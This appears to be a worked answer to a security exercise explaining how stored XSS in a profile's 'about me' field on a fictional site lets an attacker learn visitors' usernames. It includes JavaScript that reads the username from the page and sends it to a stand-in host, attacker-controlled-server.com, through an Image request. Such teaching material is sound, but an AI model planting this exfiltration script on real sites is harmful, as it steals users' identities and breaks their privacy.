

Eve can exploit a **Stored Cross-Site Scripting (XSS)** vulnerability to discover the usernames of users visiting her profile. Since the *about me* section is rendered and displayed to visitors without input sanitization, Eve can inject malicious HTML containing a `<script>` tag.

When a victim visits Eve's profile, the browser parses the HTML and executes the embedded JavaScript in the context of `friendly.com`. At this point, the victim is already authenticated, and the page DOM contains the username (displayed in the corner). The malicious script can interact with the DOM to extract this information and exfiltrate it to Eve's own server.

**Technical Execution & Rigorous Reasoning:**

1. **Injection & Execution Context:** Eve embeds a script in her profile:
   ```html
   <script>
     // Malicious payload
   </script>
   ```
   Due to the browser's same-origin policy, this script inherits the victim's authentication cookies and session state, and executes with full access to the page's DOM as if it were legitimate site code.

2. **DOM Traversal & Username Extraction:** The problem states the username is displayed upon login. This implies it exists as a text node within a specific DOM element (e.g., `<span id="username-corner">` or similar). The attacker's script can locate this element using standard DOM APIs. Even if the exact selector is unknown, the script can programmatically scan the DOM (e.g., `document.querySelectorAll('*')`) or target common structural patterns (e.g., elements fixed in the top-right corner via CSS) to isolate the username string.
   ```javascript
   const usernameEl = document.querySelector('.user-greeting') || document.querySelector('body > *');
   const username = usernameEl ? usernameEl.innerText.trim() : 'Unknown';
   ```

3. **Exfiltration Mechanism:** Once extracted, the script must send the data to Eve. The browser does not block cross-origin GET requests by default. The script can trigger an external HTTP request using an `Image` object, `fetch`, or `XMLHttpRequest`:
   ```javascript
   const payload = `https://attacker-controlled-server.com/logs?user=${encodeURIComponent(username)}&ts=${Date.now()}`;
   new Image().src = payload; // Stealthy GET request
   ```
   The victim's browser will silently send this request to Eve's server. Eve can then parse the URL parameters to log the visiting username alongside a timestamp.

4. **Bypass of Privacy Controls:** The site's rule that *"a user cannot know who visited his profile"* is enforced server-side (e.g., by not logging referrers or visit metadata). However, client-side JavaScript runs before or alongside the page render, independent of server-side logging. Since the extraction and exfiltration happen entirely in the victim's browser, the server never sees or blocks the data transfer. Eve thus circumvents the intended privacy guarantee purely through client-side exploitation.

**Conclusion:** By leveraging a Stored XSS vulnerability, Eve can execute arbitrary JavaScript in the context of `friendly.com`, extract the logged-in username from the victim's DOM, and silently transmit it to her own server, thereby violating user privacy and discovering profile visitors.